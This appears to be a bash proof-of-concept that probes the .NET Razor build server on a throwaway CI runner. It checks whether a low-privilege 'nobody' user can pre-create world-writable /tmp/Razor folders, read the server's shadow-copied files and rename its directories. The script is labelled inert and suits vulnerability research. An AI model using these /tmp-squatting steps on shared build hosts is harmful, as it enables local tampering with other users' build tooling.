#!/usr/bin/env bash
# V4-H066 round 3: inert synthetic Razor build-server shadow-copy boundary probe.
# No external target, credential, or customer data. Uses the ephemeral GitHub-hosted Ubuntu runner.
set -uo pipefail

DOTNET_ROOT="${DOTNET_ROOT:-$(dirname "$(readlink -f "$(which dotnet)")")}"
export DOTNET_ROOT

echo "=== HOST ==="
uname -a
id
id runner 2>&1 || true
id nobody 2>&1 || true
echo "DOTNET_ROOT=$DOTNET_ROOT"

echo "=== DOTNET SDKS ==="
which dotnet
dotnet --list-sdks
dotnet --list-runtimes | head -8

echo "=== SERVED RAZOR TOOL HASHES (rzc.dll) ==="
for v in 11.0.101 10.0.405; do
  root=$(dotnet --list-sdks | awk -v v="$v" '$1==v {print $0}' | sed -E 's/^.*\[(.*)\]$/\1/')
  rzc="$root/$v/Sdks/Microsoft.NET.Sdk.Razor/tools/rzc.dll"
  echo "-- sdk $v root=$root"
  ls -l "$rzc" 2>&1 || true
  sha256sum "$rzc" 2>&1 || true
  { strings -a "$rzc" 2>/dev/null; strings -el "$rzc" 2>/dev/null; } | grep -E 'Razor-Server|ShadowCopy' | sort -u | head -10 || true
done

clean_razor() { rm -rf /tmp/Razor-Server /tmp/Razor 2>/dev/null || true; }
kill_server() {
  pkill -f 'rzc.dll server' 2>/dev/null || true
  sleep 1
  echo "remaining rzc servers:"; ps aux | grep 'rzc.dll server' | grep -v grep || true
}

cat > /tmp/v4h066-access.sh <<'EOS'
#!/usr/bin/env bash
# Runs as the unrelated local principal; inert inspection only.
set +e
echo "access uid=$(id -u) user=$(id -un)"
for base in /tmp/Razor-Server /tmp/Razor; do
  [ -e "$base" ] || continue
  echo "BASE $base"
  stat -c '%a %U:%G %F %n' "$base" 2>&1
  ls -la "$base" 2>&1 | head -8
  f=$(find "$base" -type f 2>/dev/null | head -1)
  echo "FILE $f"
  if [ -n "$f" ]; then
    head -c 16 "$f" | od -An -tx1 2>&1
    echo "read_rc=$?"
  fi
  if [ "${DO_MOVE:-0}" = 1 ] && [ "$base" = /tmp/Razor-Server ]; then
    d=$(find "$base" -mindepth 1 -maxdepth 1 -type d 2>/dev/null | head -1)
    echo "DIR_TO_MOVE $d"
    if [ -n "$d" ]; then
      mv "$d" "$d.nobody-moved" 2>&1
      echo "mv_rc=$?"
      ls -ld "$d.nobody-moved" 2>&1
    fi
  fi
done
EOS
chmod 755 /tmp/v4h066-access.sh

make_proj() {
  local v="$1" dir="$2"
  rm -rf "$dir"; mkdir -p "$dir"
  chown runner:"$(id -gn runner)" "$dir"
  printf '{\n  "sdk": { "version": "%s", "rollForward": "Disable" }\n}\n' "$v" > "$dir/global.json"
  chown runner:"$(id -gn runner)" "$dir/global.json"
  echo "--- make_proj $v $dir ---"
  runuser -u runner -- env HOME=/home/runner PATH="$PATH" DOTNET_ROOT="$DOTNET_ROOT" DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 TMPDIR=/tmp bash -c "cd '$dir' && dotnet --version && dotnet new webapp -n RZProbe -o . --no-restore" 2>&1 | tail -4
}

build_proj() {
  local dir="$1" use="$2" umaskv="${3:-0022}"
  local log="$dir/rzserver.log"
  rm -f "$log"
  runuser -u runner -- env HOME=/home/runner PATH="$PATH" DOTNET_ROOT="$DOTNET_ROOT" DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 TMPDIR=/tmp RAZORBUILDSERVER_LOG="$log" bash -c "cd '$dir' && umask $umaskv && dotnet build -p:UseRazorSourceGenerator=$use -v:m" > "$dir/build.log" 2>&1
  local rc=$?
  echo "build rc=$rc dir=$dir UseRazorSourceGenerator=$use umask=$umaskv"
  tail -8 "$dir/build.log"
  if [ -f "$log" ]; then
    echo "--- server log key lines ---"
    grep -E 'Verifying assembly|Waiting for new connection|Another server|Failed|Exception|Connecting to server|Attempt to (open|connect)' "$log" | tail -14 || true
  fi
}

show_razor() {
  echo "--- razor tree (root) ---"
  find /tmp/Razor-Server /tmp/Razor -maxdepth 5 -printf '%M %u %g %s %p\n' 2>/dev/null | sort | head -80
  echo "--- razor file count: $(find /tmp/Razor-Server /tmp/Razor -type f 2>/dev/null | wc -l) ---"
}

nobody_access() {
  runuser -u nobody -- env DO_MOVE="${1:-0}" bash /tmp/v4h066-access.sh 2>&1
}

echo; echo "########## PHASE A: 11.0.101 stock webapp, default source generator (negative reachability control) ##########"
clean_razor; kill_server
make_proj 11.0.101 /home/runner/rz-a
build_proj /home/runner/rz-a true 0022
show_razor

echo; echo "########## PHASE B: 11.0.101 legacy Razor server path (UseRazorSourceGenerator=false), default umask, no attacker pre-create ##########"
clean_razor; kill_server
make_proj 11.0.101 /home/runner/rz-b
build_proj /home/runner/rz-b false 0022
show_razor
nobody_access 0

echo; echo "########## PHASE C: 11.0.101 legacy path with attacker(nobody)-owned pre-created base ##########"
clean_razor; kill_server
make_proj 11.0.101 /home/runner/rz-c
install -d -o nobody -g nogroup -m 0777 /tmp/Razor 2>/dev/null || install -d -o nobody -m 0777 /tmp/Razor 2>/dev/null || true
install -d -o nobody -g nogroup -m 0777 /tmp/Razor/ShadowCopy 2>/dev/null || true
install -d -o nobody -g nogroup -m 0777 /tmp/Razor-Server 2>/dev/null || install -d -o nobody -m 0777 /tmp/Razor-Server 2>/dev/null || true
stat -c '%a %U:%G %F %n' /tmp/Razor-Server /tmp/Razor /tmp/Razor/ShadowCopy 2>&1 || true
build_proj /home/runner/rz-c false 0022
show_razor
nobody_access 1

echo; echo "########## PHASE D: 11.0.101 legacy path, umask 0077, no attacker pre-create ##########"
clean_razor; kill_server
make_proj 11.0.101 /home/runner/rz-d
build_proj /home/runner/rz-d false 0077
show_razor
nobody_access 0

echo; echo "########## PHASE E: 10.0.405 legacy path with attacker-owned base ##########"
clean_razor; kill_server
make_proj 10.0.405 /home/runner/rz-e
install -d -o nobody -g nogroup -m 0777 /tmp/Razor 2>/dev/null || install -d -o nobody -m 0777 /tmp/Razor 2>/dev/null || true
install -d -o nobody -g nogroup -m 0777 /tmp/Razor/ShadowCopy 2>/dev/null || true
install -d -o nobody -g nogroup -m 0777 /tmp/Razor-Server 2>/dev/null || install -d -o nobody -m 0777 /tmp/Razor-Server 2>/dev/null || true
stat -c '%a %U:%G %F %n' /tmp/Razor-Server /tmp/Razor /tmp/Razor/ShadowCopy 2>&1 || true
build_proj /home/runner/rz-e false 0022
show_razor
nobody_access 1

echo; echo "=== cleanup ==="
kill_server
clean_razor
echo DONE
